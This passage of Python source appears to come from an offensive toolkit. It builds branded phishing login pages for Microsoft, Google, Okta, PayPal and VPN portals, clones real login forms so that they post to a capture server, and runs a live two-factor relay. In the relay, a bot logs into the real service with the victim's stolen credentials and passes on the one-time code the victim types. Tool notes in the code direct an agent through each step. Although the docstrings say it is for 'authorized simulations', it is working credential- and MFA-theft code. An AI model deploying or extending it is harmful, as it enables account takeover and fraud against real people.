        links = re.findall(r"https?://[^\s\"'<>)]+", body)[:6]
        return {"id": msg_id, "from": frm, "subject": subj,
                "body": re.sub(r"\s+", " ", body).strip()[:4000],
                "codes": codes, "links": links}


# ==========================================================================
# PHISHING PAGE BUILDER + CAPTURE SERVER
# ==========================================================================
PAGE_TEMPLATES = ("generic", "o365", "gmail", "vpn", "sharepoint", "okta", "paypal")

_BRANDS = {
    "o365": ("Microsoft", "#0078d4", "Sign in to your account",
             "Microsoft account", "Work or school, or personal Microsoft account"),
    "gmail": ("Google", "#1a73e8", "Sign in", "Google", "Use your Google Account"),
    "vpn": ("Remote Access", "#0b5fff", "VPN Portal — Sign in",
            "Corporate VPN", "Use your directory credentials"),
    "sharepoint": ("Microsoft", "#0364b8", "Sign in to SharePoint",
                   "SharePoint Online", "Work or school account"),
    "okta": ("Okta", "#00297a", "Sign In", "Okta", "Username and password required"),
    "paypal": ("PayPal", "#003087", "Log in to your account", "PayPal",
               "Pay with your PayPal account"),
    "generic": ("Sign in", "#2f6fed", "Sign in to continue", "Portal",
                "Enter your credentials"),
}


class PhishPageBuilder:
    """Builds credential-capture pages for authorized simulations.

    Every generated page carries an X-Simulation marker, an HTML comment
    footer, and a nonce so a page found in the wild can be attributed to this
    engagement. Captured values are written to JSONL and never executed.
    """

    def build(self, template="generic", title=None, subtitle=None,
              brand_label=None, fields=None, redirect="https://example.org/",
              target_url=None, nonce=None):
        tpl = template if template in _BRANDS else "generic"
        brand, accent, d_title, d_brand, d_sub = _BRANDS[tpl]
        title = title or d_title
        subtitle = subtitle or d_sub
        brand_label = brand_label or d_brand
        fields = fields or [{"name": "username", "type": "text",
                             "label": "Email or username", "placeholder": "name@company.com"},
                            {"name": "password", "type": "password",
                             "label": "Password", "placeholder": ""}]
        nonce = nonce or PhishPageBuilder.nonce()
        inputs = []
        for f in fields:
            name = _html.escape(str(f.get("name") or "field"))
            typ = _html.escape(str(f.get("type") or "text"))
            label = _html.escape(str(f.get("label") or name))
            ph = _html.escape(str(f.get("placeholder") or ""))
            inputs.append(
                f'      <label for="{name}">{label}</label>\n'
                f'      <input id="{name}" name="{name}" type="{typ}" '
                f'placeholder="{ph}" autocomplete="off" required>')
        note = ""
        if target_url:
            note = f"<!-- cloned from: {_html.escape(target_url[:300])} -->"
        return f"""<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="x-simulation" content="{nonce}">
<title>{_html.escape(title)}</title>
{note}
<style>
 *{{box-sizing:border-box}}
 body{{margin:0;font:15px/1.5 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;
   background:#f3f4f6;color:#1f2328;display:flex;min-height:100vh;align-items:center;justify-content:center}}
 .card{{background:#fff;padding:34px 30px;border-radius:10px;width:100%;max-width:400px;
   box-shadow:0 2px 14px rgba(0,0,0,.10)}}
 .brand{{display:flex;align-items:center;gap:9px;font-weight:600;font-size:17px;margin-bottom:20px}}
 .logo{{width:26px;height:26px;border-radius:5px;background:{accent};flex:none}}
 h1{{font-size:21px;margin:0 0 6px}}
 p.sub{{color:#5b6573;font-size:13px;margin:0 0 20px}}
 label{{display:block;font-size:13px;font-weight:600;margin:12px 0 5px}}
 input{{width:100%;padding:10px 12px;border:1px solid #c9d1d9;border-radius:6px;font-size:15px}}
 input:focus{{outline:2px solid {accent};border-color:{accent}}}
 button{{width:100%;margin-top:22px;padding:11px;border:0;border-radius:6px;
   background:{accent};color:#fff;font-size:15px;font-weight:600;cursor:pointer}}
 .foot{{margin-top:18px;font-size:11px;color:#8b98a8;text-align:center}}
 .foot a{{color:{accent};text-decoration:none}}
</style></head>
<body>
<div class="card">
  <div class="brand"><span class="logo"></span>{_html.escape(brand_label)}</div>
  <h1>{_html.escape(title)}</h1>
  <p class="sub">{_html.escape(subtitle)}</p>
  <form method="POST" action="/__capture">
{chr(10).join(inputs)}
    <input type="hidden" name="__redirect" value="{_html.escape(redirect)}">
    <input type="hidden" name="__nonce" value="{nonce}">
    <button type="submit">Sign in</button>
  </form>
  <div class="foot">Authorized security simulation · {nonce}</div>
</div>
</body></html>"""

    def clone(self, url, capture_redirect="https://example.org/", timeout=TIMEOUT):
        """Rewrite a real login page so its form posts to the capture endpoint."""
        r = requests.get(url, timeout=timeout, verify=False,
                         headers={"User-Agent": "Mozilla/5.0 (compatible; APEX simulate)"})
        page = r.text
        forms = re.findall(r"<form\b[^>]*>", page, re.I)
        fields = re.findall(r"<input\b[^>]*>", page, re.I)
        names = []
        for f in fields:
            m = re.search(r'name\s*=\s*["\']([^"\']+)["\']', f, re.I)
            t = re.search(r'type\s*=\s*["\']([^"\']+)["\']', f, re.I)
            if m and (t.group(1).lower() if t else "text") not in ("hidden", "submit"):
                names.append({"name": m.group(1),
                              "type": "password" if t and t.group(1).lower() == "password" else "text",
                              "label": m.group(1).replace("_", " ").title(),
                              "placeholder": ""})
        for f in forms:
            page = page.replace(f, '<form method="POST" action="/__capture">', 1)
        nonce = PhishPageBuilder.nonce()
        inject = (f'<meta name="x-simulation" content="{nonce}">'
                  f'<input type="hidden" name="__nonce" value="{nonce}">'
                  f'<input type="hidden" name="__redirect" value="{_html.escape(capture_redirect)}">')
        page = re.sub(r"(<form\b[^>]*>)", r"\1" + inject.replace("\\", "\\\\"), page,
                      count=1, flags=re.I)
        if "__nonce" not in page:      # no form at all: fall back to a built page
            return self.build(template="generic", target_url=url,
                              redirect=capture_redirect), names, nonce
        return page, names, nonce

    @staticmethod
    def nonce():
        return "SIM-" + hashlib.sha256(
            f"{time.time()}{random.random()}".encode()).hexdigest()[:10].upper()


class RelaySession:
    """One captured credential pair plus its live 2FA handshake.

    Two independent callers rendezvous here:

      victim thread  creates the session, then waits for `verdict` (does the
                     target want a code?) and later for `code_result` (did the
                     code the victim typed actually work?)
      bot thread     reads the creds, logs in, sets `verdict`, waits for
                     `code`, and reports `code_result`

    Every wait is bounded by the caller and each transition wakes the other
    side, so neither can block forever on a peer that never arrives.
    """

    STATES = ("captured", "logging_in", "awaiting_2fa", "code_received",
              "done", "failed", "expired")

    USER_KEYS = ("username", "user", "email", "login", "identifier",
                 "userid", "user_id", "account", "mail", "uname")
    PASS_KEYS = ("password", "pass", "pwd", "passwd", "passphrase", "secret")
    CODE_KEYS = ("code", "otp", "token", "mfa", "twofa", "2fa", "totp",
                 "verification_code", "authcode", "pin")

    def __init__(self, sid, fields=None, ip="", ua="", nonce="", title="",
                 redirect="https://example.org/"):
        self.sid = sid
        self.fields = dict(fields or {})
        self.ip = ip
        self.ua = ua
        self.nonce = nonce
        self.title = title
        self.redirect = redirect
        self.created = time.time()
        self.updated = self.created
        self.state = "captured"
        self.verdict = None          # no_2fa | 2fa_required | login_failed
        self.challenge_hint = ""
        self.code = None
        # Last code the victim submitted, kept after consumption so the
        # dashboard can still show it once the bot has taken it. A consumed
        # code must not be replayable, so `code` clears while this persists.
        self.last_code = None
        self.code_result = None      # True | False | None
        self.attempts = 0
        self.max_attempts = 5
        self.notes = []
        self.cond = threading.Condition()
        low = {str(k).lower(): v for k, v in self.fields.items()}
        self.username = next((low[k] for k in self.USER_KEYS if low.get(k)), "")
        self.password = next((low[k] for k in self.PASS_KEYS if low.get(k)), "")

    def _touch(self):
        self.updated = time.time()

    def set(self, **kw):
        """Apply a state change and wake every waiter."""
        with self.cond:
            for k, v in kw.items():
                setattr(self, k, v)
            self._touch()
            self.cond.notify_all()
        return self

    def note(self, text):
        with self.cond:
            self.notes.append({"at": _now(), "note": str(text)[:300]})
            self.notes = self.notes[-20:]
            self._touch()
        return self

    def wait(self, pred, timeout):
        """Block until pred() is true or the timeout expires. Never unbounded."""
        deadline = time.time() + max(0.0, float(timeout))
        with self.cond:
            while not pred():
                left = deadline - time.time()
                if left <= 0:
                    return False
                self.cond.wait(min(left, 1.0))
            return True

    def wait_verdict(self, timeout):
        return self.wait(lambda: self.verdict is not None, timeout)

    def wait_code(self, timeout):
        return self.wait(lambda: self.code is not None, timeout)

    def wait_result(self, timeout):
        return self.wait(lambda: self.code_result is not None, timeout)

    def expired(self, ttl):
        return (time.time() - self.created) > float(ttl)

    def age(self):
        return round(time.time() - self.created, 1)

    def public(self, reveal=True):
        """Serialisable view. reveal=False hides the credential material."""
        d = {"session": self.sid, "state": self.state, "age_s": self.age(),
             "ip": self.ip, "nonce": self.nonce,
             "verdict": self.verdict,
             "challenge_hint": self.challenge_hint,
             "attempts": self.attempts, "max_attempts": self.max_attempts,
             "code_result": self.code_result,
             "last_code": self.last_code,
             "field_names": sorted(self.fields.keys()),
             "notes": self.notes[-6:]}
        if reveal:
            d["username"] = self.username
            d["password"] = self.password
            d["code"] = self.code
        return d


class PhishServer:
    """Local capture server. One campaign at a time, threaded, stoppable."""

    def __init__(self, log_path):
        self.log_path = log_path
        self.lock = threading.RLock()
        self.httpd = None
        self.thread = None
        self.state = {"running": False, "port": None, "page": None, "title": None,
                      "nonce": None, "redirect": None, "served": 0, "captures": 0,
                      "started": None, "bind": None,
                      "relay": False, "hold_seconds": 90, "session_ttl": 900}
        # Two-factor relay registry. Empty and unused unless a campaign
        # is started with relay=True, so non-2FA campaigns are unchanged.
        self.sessions = {}
        self.relay_enabled = False
        self.hold_seconds = 90.0
        self.session_ttl = 900.0
        self.on_capture = None
        os.makedirs(os.path.dirname(log_path), exist_ok=True)

    # ---------- lifecycle ----------
    def start(self, page_html, port=8088, bind="0.0.0.0", title="Sign in",
              redirect="https://example.org/", nonce=None, relay=False,
              hold_seconds=90, session_ttl=900):
        with self.lock:
            if self.state.get("running"):
                self.stop()
            server = self
            cap = {"n": 0}
            self.relay_enabled = bool(relay)
            self.hold_seconds = max(5.0, min(float(hold_seconds or 90), 600.0))
            self.session_ttl = max(60.0, float(session_ttl or 900))
            self.state["relay"] = self.relay_enabled
            self.state["hold_seconds"] = self.hold_seconds
            self.state["session_ttl"] = self.session_ttl
            if not self.relay_enabled:
                self.sessions = {}

            class Handler(BaseHTTPRequestHandler):
                protocol_version = "HTTP/1.1"

                def log_message(self, *a):
                    pass

                def _send(self, body, code=200, ctype="text/html; charset=utf-8",
                          extra=None):
                    raw = body.encode("utf-8", "replace")
                    self.send_response(code)
                    self.send_header("Content-Type", ctype)
                    self.send_header("Content-Length", str(len(raw)))
                    for k, v in (extra or {}).items():
                        self.send_header(k, v)
                    self.end_headers()
                    try:
                        self.wfile.write(raw)
                    except Exception:
                        pass

                def do_GET(self):
                    with server.lock:
                        server.state["served"] += 1
                        page = server.state["page"]
                    u = urlparse(self.path)
                    if u.path in ("/", "/index.html", "/login", "/signin", "/auth"):
                        return self._send(page or "<h1>no page</h1>")
                    if u.path == "/__health":
                        return self._send(json.dumps({"ok": True}),
                                          ctype="application/json")
                    # ---- 2FA relay endpoints ----
                    if u.path == "/__relay/state":
                        sid = (parse_qs(u.query).get("s") or [""])[0]
                        sess = server.session(sid)
                        if not sess:
                            return self._send(json.dumps(
                                {"ok": False, "error": "unknown session"}),
                                code=404, ctype="application/json")
                        return self._send(json.dumps(
                            {"ok": True, "state": sess.state,
                             "verdict": sess.verdict,
                             "attempts": sess.attempts,
                             "code_result": sess.code_result}),
                            ctype="application/json")
                    if u.path.startswith("/__2fa/"):
                        sid = u.path.split("/__2fa/", 1)[1].strip("/")
                        sess = server.session(sid)
                        if not sess:
                            return self._send("<h1>Session expired</h1>", code=404)
                        if sess.code_result is True:
                            return self._send(server._success_page(sess))
                        return self._send(server._twofa_page(sess))
                    return self._send("<h1>404</h1>", code=404)

                def do_POST(self):
                    ln = int(self.headers.get("Content-Length") or 0)
                    raw = self.rfile.read(min(ln, 65536)).decode("utf-8", "replace")
                    form = {k: v[0] for k, v in
                            parse_qs(raw, keep_blank_values=True).items()}
                    u = urlparse(self.path)

                    # ---- the victim submits a 2FA code ----
                    if u.path.startswith("/__2fa/"):
                        sid = u.path.split("/__2fa/", 1)[1].strip("/")
                        sess = server.session(sid)
                        if not sess:
                            return self._send("<h1>This session has expired.</h1>",
                                              code=404)
                        low = {str(k).lower(): v for k, v in form.items()}
                        code = ""
                        for k in RelaySession.CODE_KEYS:
                            if low.get(k):
                                code = str(low[k]).strip()
                                break
                        if not code:
                            code = next((str(v).strip() for v in form.values()
                                         if str(v).strip()), "")
                        if not code:
                            return self._send(server._twofa_page(
                                sess, error="Enter the code to continue."))
                        with server.lock:
                            sess.attempts += 1
                            attempt = sess.attempts
                        # Hand the code to the bot and WAIT for it to report
                        # whether the target accepted it.
                        sess.set(code=code, code_result=None,
                                 state="code_received")
                        if not sess.wait_result(server.hold_seconds):
                            return self._send(server._waiting_page(sid))
                        if sess.code_result is True:
                            return self._send(server._success_page(sess))
                        if attempt >= sess.max_attempts:
                            sess.set(state="failed", verdict="too_many_attempts")
                            return self._send(server._success_page(sess))
                        return self._send(server._twofa_page(
                            sess, error="That code did not work. Try again.",
                            attempt=attempt + 1))

                    # ---- the victim submits username + password ----
                    redirect = form.pop("__redirect", None) or server.state.get("redirect")
                    nonce = form.pop("__nonce", None) or server.state.get("nonce")
                    rec = {"capture_id": uuid_short(), "time": _now(),
                           "ip": self.client_address[0],
                           "user_agent": self.headers.get("User-Agent", "")[:200],
                           "path": self.path[:300],
                           "fields": form,
                           "nonce": nonce,
                           "subject": (server.state.get("title") or "capture")[:120]}
                    with server.lock:
                        server.state["captures"] += 1
                        cap["n"] += 1
                    with open(server.log_path, "a", encoding="utf-8") as f:
                        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
                    try:
                        server.on_capture and server.on_capture(rec)
                    except Exception:
                        pass

                    # Relay mode: hold this response open while the bot logs in,
                    # then ask for a code only if the target asked for one. This
                    # is the rendezvous: the victim's request stays parked here
                    # until wait_verdict() is woken by a bot transition.
                    if server.relay_enabled:
                        sess = server.open_session(rec, redirect=redirect)
                        rec["relay_session"] = sess.sid
                        if not sess.wait_verdict(server.hold_seconds):
                            return self._send(server._waiting_page(sess.sid))
                        if sess.verdict == "2fa_required":
                            return self._send(server._twofa_page(sess))
                        if sess.verdict == "login_failed":
                            return self._send(server._success_page(sess))
                        sess.set(state="done")
                        return self._send(server._success_page(sess))

                    self._send("<html><body><p>Signing you in&hellip;</p>"
                               "<script>location.replace(" +
                               json.dumps(redirect or "https://example.org/") +
                               ");</script></body></html>")

                def do_HEAD(self):
                    self._send("")

            for attempt in range(12):
                p = port + attempt
                try:
                    self.httpd = ThreadingHTTPServer((bind, p), Handler)
                    self.httpd.daemon_threads = True
                    self.state.update({
                        "running": True, "port": p, "page": page_html,
                        "title": title, "nonce": nonce, "redirect": redirect,
                        "served": 0, "captures": 0, "started": _now(), "bind": bind})
                    break
                except OSError:
                    if attempt == 11:
                        raise RuntimeError(f"no free port in {port}-{port + 11}")
            self.thread = threading.Thread(target=self.httpd.serve_forever,
                                           daemon=True)
            self.thread.start()
            return dict(self.state)

    # ---------- 2FA relay ----------
    def open_session(self, rec, redirect=None):
        """Create a relay session from a capture record."""
        sid = uuid_short()
        sess = RelaySession(
            sid, fields=rec.get("fields") or {},
            ip=rec.get("ip", ""), ua=rec.get("user_agent", ""),
            nonce=rec.get("nonce") or "", title=rec.get("subject") or "",
            redirect=redirect or self.state.get("redirect")
                      or "https://example.org/")
        with self.lock:
            self.sessions[sid] = sess
            self._prune()
        return sess

    def session(self, sid):
        with self.lock:
            return self.sessions.get(str(sid or "").strip())

    def _prune(self):
        """Drop finished sessions older than 10 minutes and anything past TTL."""
        now = time.time()
        for k, s in list(self.sessions.items()):
            age = now - s.created
            if age > self.session_ttl:
                s.set(state="expired")
                del self.sessions[k]
            elif s.state in ("done", "failed") and age > 600:
                del self.sessions[k]
        if len(self.sessions) > 200:
            for k in sorted(self.sessions,
                            key=lambda x: self.sessions[x].created)[:100]:
                self.sessions.pop(k, None)

    def relay_list(self, reveal=True):
        with self.lock:
            self._prune()
            items = sorted(self.sessions.values(),
                           key=lambda s: s.created, reverse=True)
        return [s.public(reveal=reveal) for s in items]

    def relay_get(self, sid, reveal=True):
        s = self.session(sid)
        return s.public(reveal=reveal) if s else None

    def relay_control(self, sid, action, **kw):
        """Bot-side transitions. Returns the session view or an error dict."""
        s = self.session(sid)
        if not s:
            return {"ok": False, "error": "unknown session: %s" % sid,
                    "sessions": [x["session"] for x in self.relay_list(False)]}
        action = str(action or "").lower()
        if action in ("begin", "logging_in", "login"):
            s.set(state="logging_in", verdict=None)
            return {"ok": True, "session": s.public(),
                    "login": {"username": s.username, "password": s.password},
                    "note": "log in now with tool=http_request, then call "
                            "phish2fa action=need if the target asks for a code, "
                            "or action=no_2fa if it does not"}
        if action in ("need", "need_2fa", "awaiting_2fa", "ask"):
            hint = str(kw.get("hint") or kw.get("challenge") or "").strip()
            s.set(state="awaiting_2fa", verdict="2fa_required",
                  challenge_hint=hint or s.challenge_hint or
                  "Enter the verification code sent to your device.")
            return {"ok": True, "session": s.public(),
                    "note": "the victim's page now shows the code prompt; call "
                            "action=wait_code to receive what they type"}
        if action in ("no_2fa", "done_login", "authenticated"):
            s.set(state="done", verdict="no_2fa")
            return {"ok": True, "session": s.public(),
                    "note": "victim page completed without a 2FA challenge"}
        if action in ("login_failed", "bad_login", "failed_login"):
            s.set(state="failed", verdict="login_failed")
            return {"ok": True, "session": s.public(),
                    "note": "victim page completed; the credentials did not "
                            "authenticate"}
        if action in ("code_result", "result", "code_ok"):
            ok = kw.get("ok")
            if ok is None:
                ok = str(kw.get("result") or "").lower() in ("1", "true", "ok",
                                                             "yes", "accepted")
            # A successful code ends the handshake, so close the session out.
            # Without this it sat in "code_received" forever after a success.
            if ok:
                s.set(code_result=True, state="done")
            else:
                s.set(code_result=False, state="awaiting_2fa")
            return {"ok": True, "session": s.public(),
                    "note": "the victim's page was released"}
        if action in ("wait_code", "get_code", "code"):
            timeout = max(1.0, min(float(kw.get("timeout") or 120), 600.0))
            got = s.wait_code(timeout)
            if not got:
                return {"ok": False, "timeout": True, "session": s.public(False),
                        "error": "no code submitted within %ss" % int(timeout),
                        "hint": "the victim may have abandoned the page; do not "
                                "invent a code - report that the relay timed out"}
            code = s.code
            # Consumed, but remembered: the operator still wants to read it on
            # the dashboard after the bot has submitted it to the target.
            s.set(last_code=code, code=None)
            return {"ok": True, "code": code, "session": s.public(False),
                    "note": "submit this to the target, then call "
                            "action=code_result with ok=true|false"}
        if action in ("fail", "close", "abort"):
            s.set(state="failed", verdict=s.verdict or "aborted")
            return {"ok": True, "session": s.public()}
        if action in ("done", "finish", "close_ok"):
            s.set(state="done")
            return {"ok": True, "session": s.public()}
        return {"ok": False, "error": "unknown action",
                "actions": ["list", "get", "begin", "need", "no_2fa",
                            "login_failed", "wait_code", "code_result",
                            "done", "fail"]}

    # ---------- relay page renderers ----------
    def _title_text(self):
        return _html.escape(str(self.state.get("title") or "Sign in"))

    def _shell(self, inner, nonce=None):
        n = _html.escape(str(nonce or self.state.get("nonce") or ""))
        css = (
            "*{box-sizing:border-box}"
            "body{margin:0;min-height:100vh;display:flex;align-items:center;"
            "justify-content:center;background:#f3f4f6;"
            "font:15px/1.45 -apple-system,Segoe UI,Roboto,Helvetica,Arial}"
            ".card{width:100%;max-width:400px;background:#fff;"
            "border:1px solid #e5e7eb;border-radius:10px;padding:28px 26px;"
            "box-shadow:0 8px 24px rgba(15,23,42,.07)}"
            "h1{font-size:20px;margin:0 0 6px;font-weight:600}"
            "p.sub{color:#6b7280;margin:0 0 20px;font-size:13px}"
            "label{display:block;font-size:13px;font-weight:500;margin:0 0 6px}"
            "input{width:100%;padding:11px 12px;border:1px solid #d1d5db;"
            "border-radius:7px;font-size:16px}"
            "input:focus{outline:none;border-color:#2563eb;"
            "box-shadow:0 0 0 3px rgba(37,99,235,.12)}"
            "button{width:100%;margin-top:16px;padding:11px;border:0;"
            "border-radius:7px;background:#2563eb;color:#fff;font-size:15px;"
            "font-weight:600;cursor:pointer}"
            ".err{background:#fef2f2;border:1px solid #fecaca;color:#991b1b;"
            "padding:9px 11px;border-radius:7px;font-size:13px;margin:0 0 14px}"
            ".hint{color:#4b5563;font-size:13px;margin:0 0 16px}"
            ".foot{margin-top:20px;text-align:center;color:#9ca3af;font-size:11px}")
        return (
            "<!doctype html><html><head><meta charset=" + '"utf-8"' + ">"
            '<meta name="viewport" content="width=device-width,initial-scale=1">'
            "<title>" + self._title_text() + "</title>"
            "<style>" + css + "</style></head><body>"
            '<div class="card"><h1>' + self._title_text() + "</h1>" + inner
            + '<div class="foot">Authorized security simulation &middot; '
            + n + "</div></div></body></html>")

    def _twofa_page(self, sess, error="", attempt=0):
        """The code prompt. Only ever served after the target demanded a code."""
        hint = (_html.escape(sess.challenge_hint)
                if sess.challenge_hint else
                "Enter the verification code sent to your phone or email.")
        err = ('<div class="err">' + _html.escape(error) + "</div>") if error else ""
        inner = (
            err
            + '<p class="hint">' + hint + "</p>"
            + '<form method="POST" action="/__2fa/' + _html.escape(sess.sid) + '">'
            + '<label for="code">Verification code</label>'
            + '<input id="code" name="code" inputmode="numeric"'
            + ' autocomplete="one-time-code" autofocus placeholder="Enter code">'
            + '<button type="submit">Verify</button></form>')
        return self._shell(inner, sess.nonce)

    def _success_page(self, sess):
        """Terminal page. Mirrors the original redirect for non-2FA campaigns."""
        target = sess.redirect or "https://example.org/"
        inner = ('<p class="hint">Your session has been verified.</p>'
                 + "<script>setTimeout(function(){location.replace("
                 + json.dumps(target) + ")},1200);</script>")
        return self._shell(inner, sess.nonce)

    def _waiting_page(self, sid):
        """Hold expired without a verdict: poll instead of failing the victim."""
        esc = _html.escape(str(sid))
        inner = (
            '<p class="hint">Verifying your session&hellip;</p>'
            '<p class="sub">This can take a few seconds. Do not close this '
            "page.</p>"
            + "<script>(function p(){"
            + "fetch('/__relay/state?s=" + esc + "',{cache:'no-store'})"
            + ".then(function(r){return r.json()}).then(function(d){"
            + "if(!d.ok){setTimeout(p,2500);return}"
            + "if(d.verdict){location.replace('/__2fa/" + esc + "');return}"
            + "setTimeout(p,1500)}).catch(function(){setTimeout(p,2500)})})();"
            + "</script>")
        return self._shell(inner)

    def stop(self):
        # Release anyone parked in a rendezvous before tearing down, so
        # a victim thread never hangs on a bot that has gone away.
        with self.lock:
            pending = list(self.sessions.values())
        for s in pending:
            try:
                if s.verdict is None:
                    s.set(verdict="login_failed", state="failed")
                if s.code_result is None:
                    s.set(code_result=False)
            except Exception:
                pass
        with self.lock:
            if self.httpd:
                try:
                    self.httpd.shutdown()
                    self.httpd.server_close()
                except Exception:
                    pass
            self.httpd = None
            self.state["running"] = False
        return dict(self.state)

    on_capture = None

    def captures(self, limit=50):
        out = []
        if os.path.exists(self.log_path):
            try:
                with open(self.log_path, encoding="utf-8") as f:
                    for line in f:
                        line = line.strip()
                        if line:
                            try:
                                out.append(json.loads(line))
                            except Exception:
                                pass
            except Exception:
                pass
        return out[-limit:][::-1]

    def clear(self):
        try:
            open(self.log_path, "w").close()
        except Exception:
            pass
        with self.lock:
            self.state["captures"] = 0


def uuid_short():
    return hashlib.sha256(f"{time.time()}{random.random()}".encode()).hexdigest()[:10]
